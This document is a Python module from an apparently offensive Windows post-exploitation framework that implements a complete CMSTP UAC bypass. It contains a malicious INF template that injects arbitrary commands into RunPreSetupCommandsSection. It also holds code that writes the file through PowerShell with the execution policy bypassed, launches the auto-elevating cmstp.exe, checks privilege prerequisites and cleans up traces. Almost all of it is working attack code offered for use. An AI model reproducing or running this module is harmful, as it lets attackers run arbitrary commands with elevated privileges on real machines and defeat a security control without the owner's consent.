"""
winxploit.modules.escalation.uac.cmstp - CMSTP UAC Bypass
===========================================================

Bypasses UAC by abusing ``cmstp.exe`` (Connection Manager Profile
Installer), a Microsoft-signed binary that auto-elevates when run
with an INF file.

``cmstp.exe`` is designed to install Connection Manager service
profiles.  When run with ``/au`` (all users), it auto-elevates and
processes the supplied INF file.  The ``[RunPreSetupCommandsSection]``
of the INF file specifies commands to execute before the profile
installation -- these commands inherit the elevated context.

Attack flow:
    1. Generate a malicious INF file with a ``RunPreSetupCommandsSection``
       that contains the payload command.
    2. Execute ``cmstp.exe /au <inf_file>``.
    3. ``cmstp.exe`` auto-elevates and runs the INF pre-setup commands
       with high integrity.
    4. Cleanup: delete the INF file.

Prerequisites:
    - User must be in the local Administrators group.
    - Current integrity level must be Medium.
    - UAC not set to Always Notify.

Compatible OS: Windows 10, Windows 11

MITRE ATT&CK: T1218.003 (Signed Binary Proxy Execution: CMSTP)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# Payload factory integration: factory-generated INF can be used as an
# alternative to the hardcoded _INF_TEMPLATE below.  The factory template
# is functionally equivalent but maintained centrally in the payload engine.
from winxploit.payload.templates.script_templates import generate_inf_payload

# Multi-locale integrity level patterns for whoami /groups output
_HIGH_INTEGRITY = (
    "high mandatory level",
    "hohe verbindlichkeitsstufe",
    "niveau obligatoire élevé",
    "nivel obligatorio alto",
)
_MEDIUM_INTEGRITY = (
    "medium mandatory level",
    "mittlere verbindlichkeitsstufe",
    "niveau obligatoire moyen",
    "nivel obligatorio medio",
)
_SYSTEM_INTEGRITY = (
    "system mandatory level",
    "systemverbindlichkeitsstufe",
    "niveau obligatoire système",
    "nivel obligatorio del sistema",
)

# ---------------------------------------------------------------------------
# INF template
# ---------------------------------------------------------------------------

_INF_TEMPLATE = """\
[version]
Signature=$chicago$
AdvancedINF=2.5

[DefaultInstall_SingleUser]
UnRegisterOCXs=UnRegisterOCXSection

[UnRegisterOCXSection]
%11%\\scrobj.dll,NI,{{B54F3741-5B07-11CF-A4B0-00AA004A55E8}}

[DefaultInstall]
CustomDestination=CustInstDestSectionAllUsers
RunPreSetupCommands=RunPreSetupCommandsSection

[RunPreSetupCommandsSection]
{command}
taskkill /IM cmstp.exe /F

[CustInstDestSectionAllUsers]
49000,49001=AllUSer_LDIDSection, 7

[AllUSer_LDIDSection]
"HKLM", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\CMMGR32.EXE", "ProfileInstallPath", "%UnexpectedError%", ""

[Strings]
AppAct = "SOFTWARE\\Microsoft\\Connection Manager"
ServiceName="WinxploitCMSTP"
ShortSvcName="WinxploitCMSTP"
"""


class CMSTPBypass(BaseModule):
    """Bypass UAC using ``cmstp.exe`` INF file command execution to run
    a payload with high integrity.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/cmstp"
    description = (
        "UAC bypass via cmstp.exe INF file execution "
        "(high integrity via signed binary proxy)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1218/003/",
        "https://msitpros.com/?p=3960",
        "https://lolbas-project.github.io/lolbas/Binaries/Cmstp/",
    ]
    mitre_attack = ["T1218.003"]
    target_os = ["Windows 10", "Windows 11"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "INF file written to disk",
        "Process creation (cmstp.exe, payload)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    _inf_path: str | None

    def __init__(self) -> None:
        self._inf_path = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with high integrity",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\uac_bypass.txt",
        )
        self.register_option(
            name="USE_PAYLOAD_FACTORY",
            description=(
                "Use the payload factory's generate_inf_payload() instead of "
                "the hardcoded INF template.  The factory template is centrally "
                "maintained and may include updates not yet in this module."
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for the CMSTP UAC bypass."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            # Verify cmstp.exe exists
            stdout, _, rc = await self._exec(
                session,
                'if exist "C:\\Windows\\System32\\cmstp.exe" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout:
                return CheckResult.not_vulnerable(
                    details="cmstp.exe not found on the system",
                )

            return CheckResult.likely_vulnerable(
                confidence=0.90,
                details=details,
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the CMSTP UAC bypass."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- cmstp.exe")
        output_lines.append("=" * 70)
        output_lines.append("")

        command = sanitize_command_arg(self.get_option("COMMAND"))

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Generate malicious INF file
            inf_path = "C:\\Windows\\Temp\\winxploit_cmstp.inf"
            self._inf_path = inf_path

            output_lines.append(f"[*] Generating malicious INF file: {inf_path}")
            output_lines.append(f"[*] Payload: {command}")

            # Use payload factory INF generator if requested; otherwise use
            # the hardcoded _INF_TEMPLATE that ships with this module.
            use_factory = self.get_option("USE_PAYLOAD_FACTORY")
            if use_factory:
                output_lines.append(
                    "[*] Using payload factory generate_inf_payload()"
                )
                inf_content = generate_inf_payload(command)
            else:
                inf_content = _INF_TEMPLATE.format(command=command)

            # Write INF file via cmd echo (handles multi-line)
            # Use PowerShell for reliable multi-line write
            safe_content = inf_content.replace('"', '`"').replace("'", "''")
            ps_cmd = f"Set-Content -Path '{inf_path}' -Value '{safe_content}' -Force"

            _, stderr, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "{ps_cmd}"',
            )
            if rc != 0:
                # Fallback: write via echo line by line
                output_lines.append(
                    "[!] PowerShell write failed, trying echo fallback ..."
                )
                lines = inf_content.splitlines()
                # Write first line (overwrite)
                await self._exec(
                    session, f'echo {lines[0]}> "{inf_path}"'
                )
                # Append remaining lines
                for line in lines[1:]:
                    safe_line = line.replace("&", "^&").replace("|", "^|")
                    await self._exec(
                        session, f'echo {safe_line}>> "{inf_path}"'
                    )

            output_lines.append("[+] INF file created")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=inf_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{inf_path}"',
                    description="Malicious CMSTP INF file",
                )
            )
            output_lines.append("")

            # Step 2: Execute cmstp.exe with the INF file
            output_lines.append("[*] Launching cmstp.exe /au (auto-elevated) ...")

            # cmstp.exe sometimes requires interaction; use /s for silent
            # and start it in the background
            stdout, stderr, rc = await self._exec(
                session,
                f'cmd.exe /c start /b cmstp.exe /au "{inf_path}"',
            )

            # Wait for execution
            await self._exec(session, "ping -n 5 127.0.0.1 >nul")

            output_lines.append("[+] cmstp.exe launched with INF file")
            output_lines.append("[+] Payload should execute with high integrity")
            output_lines.append("")

            # Step 3: Verify
            if "uac_bypass.txt" in command:
                stdout, _, rc = await self._exec(
                    session,
                    "type C:\\Windows\\Temp\\uac_bypass.txt 2>nul",
                )
                if rc == 0 and stdout.strip():
                    output_lines.append(
                        f"[+] Verification: command ran as {stdout.strip()}"
                    )
                else:
                    output_lines.append(
                        "[*] Verification file not found"
                    )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"CMSTP bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "cmstp",
                "inf_path": inf_path,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1218.003"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the malicious INF file."""
        if self._inf_path:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._inf_path}"'
            )
            return rc == 0
        return True

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run standard UAC bypass pre-flight checks."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not in the local Administrators group"

        lower = stdout.lower()
        if any(kw in lower for kw in _HIGH_INTEGRITY):
            return False, "Already running with High integrity"
        if any(kw in lower for kw in _SYSTEM_INTEGRITY):
            return False, "Already running as SYSTEM"

        integrity = "Medium" if any(kw in lower for kw in _MEDIUM_INTEGRITY) else "Unknown"

        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        if consent_level == 2:
            return False, "ConsentPromptBehaviorAdmin=2 (Always Notify)"

        details = (
            f"Prerequisites met: Administrators member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
